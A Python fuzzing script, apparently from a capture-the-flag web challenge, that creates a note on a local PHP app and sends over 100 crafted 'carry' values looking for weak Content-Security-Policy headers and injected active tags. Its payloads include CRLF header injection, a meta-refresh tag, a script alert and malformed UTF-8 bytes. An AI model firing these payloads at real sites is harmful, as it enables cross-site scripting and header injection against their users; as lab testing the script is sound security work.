#!/usr/bin/env python3
from __future__ import annotations

import json
import os
import random
import re
import socket
import struct
import urllib.parse
import urllib.request
import urllib.error
from pathlib import Path


ROOT = Path(__file__).resolve().parent
PORT = int(os.environ.get("APP_PORT", "28080"))
BASE = f"http://127.0.0.1:{PORT}"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


OPENER = urllib.request.build_opener(NoRedirect)


def req(path: str, data: bytes | None = None, headers: dict[str, str] | None = None):
    request = urllib.request.Request(BASE + path, data=data, headers=headers or {})
    try:
        with OPENER.open(request, timeout=10) as res:
            return res.status, dict(res.headers), res.read(1_000_000)
    except urllib.error.HTTPError as exc:
        return exc.code, dict(exc.headers), exc.read(1_000_000)


def create_raw_note() -> str:
    name = b"''''" + struct.pack("<H", 0x1800)
    body = b"name=" + urllib.parse.quote_from_bytes(name).encode() + b"&memo=&slot=carry-highbyte"
    status, headers, _body = req("/draft.php", body, {"Content-Type": "application/x-www-form-urlencoded"})
    loc = headers.get("Location", "")
    if status != 303 or "id=" not in loc:
        raise RuntimeError(f"draft failed {status} {loc}")
    return loc


def raw_get(path: str) -> tuple[bytes, bytes]:
    request = (
        f"GET {path} HTTP/1.1\r\n"
        f"Host: 127.0.0.1:{PORT}\r\n"
        "User-Agent: codex08-carry-highbyte\r\n"
        "Connection: close\r\n\r\n"
    ).encode("ascii", "replace")
    with socket.create_connection(("127.0.0.1", PORT), timeout=10) as sock:
        sock.sendall(request)
        sock.shutdown(socket.SHUT_WR)
        chunks = []
        while True:
            data = sock.recv(65536)
            if not data:
                break
            chunks.append(data)
    raw = b"".join(chunks)
    head, sep, body = raw.partition(b"\r\n\r\n")
    return head, body if sep else b""


def cases() -> list[tuple[str, bytes]]:
    out: list[tuple[str, bytes]] = []
    out.extend([
        ("all-ff", b"\xff" * 255),
        ("all-c0", b"\xc0" * 255),
        ("all-nul", b"\x00" * 255),
        ("utf8-overlong-lt", (b"\xc0\xbc" * 128)[:255]),
        ("utf8-surrogate", (b"\xed\xa0\x80" * 85)[:255]),
        ("crlf-headerish", (b"A\r\nContent-Security-Policy: script-src *\r\nB").ljust(255, b"C")),
        ("tag-high-mix", b"<meta http-equiv=refresh content=0;url=/drop.php?slot=hi>" + b"\x80" * 190),
        ("script-high-mix", b"<script>alert(1)</script>" + b"\xff" * 232),
    ])
    rng = random.Random(0xC0D3_0029)
    for idx in range(96):
        out.append((f"rand-high-{idx:02d}", bytes(rng.randrange(0, 256) for _ in range(255))))
    return out


def classify(head: bytes, body: bytes) -> dict:
    text_head = head.decode("latin1", "replace")
    text_body = body.decode("utf-8", "replace")
    csp = ""
    for line in text_head.splitlines():
        if line.lower().startswith("content-security-policy:"):
            csp = line.split(":", 1)[1].strip()
    note_region = ""
    mh = re.search(r"<h1>(.*?)</h1>", text_body, re.S | re.I)
    mm = re.search(r'<section class="memo">(.*?)</section>', text_body, re.S | re.I)
    if mh:
        note_region += mh.group(1)
    if mm:
        note_region += "\n" + mm.group(1)
    return {
        "status_line": text_head.splitlines()[0] if text_head else "",
        "csp": csp,
        "body_len": len(body),
        "head_len": len(head),
        "note_raw_active": len(re.findall(r"<\s*(script|img|svg|meta|iframe|object|embed|link|form)\b", note_region, re.I)),
        "script_count": len(re.findall(r"<script\b", text_body, re.I)),
        "has_nhnc": "NHNC{" in text_body,
        "body_prefix": text_body[:500],
    }


def main() -> int:
    base_loc = create_raw_note()
    results = []
    for label, carry in cases():
        path = base_loc + "&carry=" + urllib.parse.quote_from_bytes(carry, safe="")
        try:
            head, body = raw_get(path)
            row = {"label": label, "path_len": len(path), **classify(head, body)}
        except Exception as exc:
            row = {"label": label, "error": type(exc).__name__ + ":" + str(exc)}
        results.append(row)
    report = {
        "base": BASE,
        "base_location": base_loc,
        "total": len(results),
        "bad_csp": [r for r in results if r.get("csp") and "default-src 'none'" not in r.get("csp", "")],
        "no_csp_with_body": [r for r in results if not r.get("csp") and r.get("body_len", 0) > 0],
        "active_hits": [r for r in results if r.get("note_raw_active")],
        "errors": [r for r in results if "error" in r],
    }
    (ROOT / "29_carry_highbyte_web_fuzz.json").write_text(json.dumps(report, indent=2, sort_keys=True))
    lines = [
        "# carry high-byte web fuzz",
        f"base={BASE}",
        f"total={report['total']}",
        f"bad_csp={len(report['bad_csp'])}",
        f"no_csp_with_body={len(report['no_csp_with_body'])}",
        f"active_hits={len(report['active_hits'])}",
        f"errors={len(report['errors'])}",
    ]
    for row in report["active_hits"][:10]:
        lines.append(f"active {row['label']} status={row.get('status_line')} csp={row.get('csp')!r}")
    for row in report["errors"][:10]:
        lines.append(f"error {row['label']} {row['error']}")
    (ROOT / "29_carry_highbyte_web_fuzz.out").write_text("\n".join(lines) + "\n")
    print("\n".join(lines))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
